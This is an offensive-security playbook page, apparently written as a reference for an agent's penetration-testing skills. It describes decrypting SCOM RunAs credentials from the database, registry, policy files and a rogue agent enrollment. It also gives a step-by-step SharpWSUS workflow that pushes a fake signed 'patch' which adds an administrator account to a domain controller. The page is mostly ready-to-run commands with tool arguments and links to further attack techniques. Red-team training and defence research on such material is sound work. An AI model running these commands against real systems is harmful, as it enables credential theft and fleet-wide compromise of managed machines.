# SCOM & WSUS — Credential Recovery & Malicious Patch Push

## SCOM

System Center Operations Manager (SCOM) monitors server/application health
across the estate. Its **"RunAs" credentials** — accounts SCOM uses to
execute monitoring workflows under a different identity than the default
Local System / Action Account — are stored encrypted and recoverable
through several channels once you have local admin on a SCOM management
server or agent.

```
[breakfix/SharpSCOM]  — interact with SCOM, decrypt RunAs credentials
[nccgroup/SCOMDecrypt] — decrypt RunAs credentials from the SCOM database
```

### Recovery from the SCOM Database

Locate the backing database, then decrypt directly against it:

```powershell
# Registry keys pointing at the OperationsManager database
HKLM\SOFTWARE\Microsoft\System Center\2010\Common\Database\DatabaseServerName
HKLM\SOFTWARE\Microsoft\System Center\2010\Common\Database\DatabaseName

.\SCOMDecrypt.exe
powershell-import C:\path\to\SCOMDecrypt.ps1
powershell Invoke-SCOMDecrypt
```

### Recovery via Registry

RunAs material is cached under the HealthService parameters for each
management group:

```
HKLM\SYSTEM\CurrentControlSet\Services\HealthService\Parameters\Management Groups\<MGMT_GROUP>\SSDB\SSIDs\
```
```powershell
.\SharpSCOM.exe DecryptRunAs
```

### Recovery via Policy File

The connector configuration cache holds a DPAPI-protected RunAs blob:

```powershell
type "C:\Program Files\Microsoft Monitoring Agent\Agent\Health Service State\Connector Configuration Cache\<MGMT_GROUP>\OpsMgrConnector.Config"
SharpSCOM DecryptPolicy /data:<base64-encrypted-data>
```

### Recovery via Rogue Agent Enrollment

Enrolling a fake new agent against the management group and requesting its
policy yields a decryptable RunAs blob without needing existing agent
material — find the management group name from the same registry path used
above:

```powershell
SharpSCOM.exe autoenroll /managementgroup:SCOM1 /server:scom.domain.lab /hostname:fake1.domain.lab /outfile:C:\Users\admin\desktop\policy_new.xml
SharpSCOM.exe decryptpolicy /data:"DAEAAA<REDACTED>" /key:<RSAKeyValue><Modulus><REDACTED></D></RSAKeyValue>
```


## WSUS

WSUS is deprecated but
still ships in Server 2025 and serves many estates: expect it beside a migration to
Intune or Autopatch.

Abuse requires a **Microsoft-signed binary** — WSUS
enforces this at the client, so the payload must be a legitimate signed executable (e.g.
`psexec.exe`) with attacker-controlled arguments, not an unsigned payload.

[SharpWSUS](https://github.com/nettitude/SharpWSUS) drives the full flow —
locate, inspect, create a malicious "patch", approve it for a target, verify,
then clean up:

```powershell
# 1. Locate the WSUS server (client-side registry, or on the server itself)
reg query HKLM\Software\Policies\Microsoft\Windows\WindowsUpdate
SharpWSUS.exe locate

# 2. After compromising the WSUS server, enumerate approvable content
SharpWSUS.exe inspect

# 3. Create a malicious patch — signed binary + attacker-controlled args
SharpWSUS.exe create /payload:"C:\Users\ben\Documents\pk\psexec.exe" `
  /args:"-accepteula -s -d cmd.exe /c \"net user WSUSDemo Password123! /add ^& net localgroup administrators WSUSDemo /add\"" `
  /title:"WSUSDemo"

# 4. Approve/deploy against a specific target — scope this narrowly, this is
#    the step with fleet-wide blast-radius potential if the group is broad
SharpWSUS.exe approve /updateid:5d667dfd-c8f0-484d-8835-59138ac0e127 /computername:bloredc2.blorebank.local /groupname:"Demo Group"

# 5. Confirm the deployment landed
SharpWSUS.exe check /updateid:5d667dfd-c8f0-484d-8835-59138ac0e127 /computername:bloredc2.blorebank.local

# 6. Clean up — always, and especially given the blast radius
SharpWSUS.exe delete /updateid:5d667dfd-c8f0-484d-8835-59138ac0e127 /computername:bloredc2.blorebank.local /groupname:"Demo Group"
```


## Next steps

- Extracted secrets (SCCM NAA/TS/Collection Variable, MDT share creds, SCOM RunAs) → `skill_ref('ad-methodology', 'credential-access')`
- Client-push coercion, site-DB/AdminService relay → `references/sccm-takeover-elevate.md`; the MDT monitoring service's coerced account → `references/mdt.md` § Monitoring Service; PXE/network-boot surface → `skill_ref('ad-methodology', 'relay-host-to-host')` § PXE boot image attacks
- MachineAccountQuota for registering approved SCCM devices → `skill_ref('ad-methodology', 'recon-objects')` § MachineAccountQuota
- Kerberos delegation on site-server/DP computer accounts → `skill_ref('ad-methodology', 'kerberos-delegation')`
- CcmExec hijack + backdoored deployment as persistence → `references/sccm-client-persistence.md`
- Multi-domain/forest SCCM hierarchies across a trust → `skill_ref('ad-methodology', 'trusts')`
- Certificate-based client auth on hardened MPs/DPs → `skill_ref('adcs-methodology', 'adcs-enumeration')`
- Intune-managed estate (cloud deployment lane) → `cloud-azure-methodology` (`skill_ref('cloud-azure-methodology', 'ca-device-bypass')`)
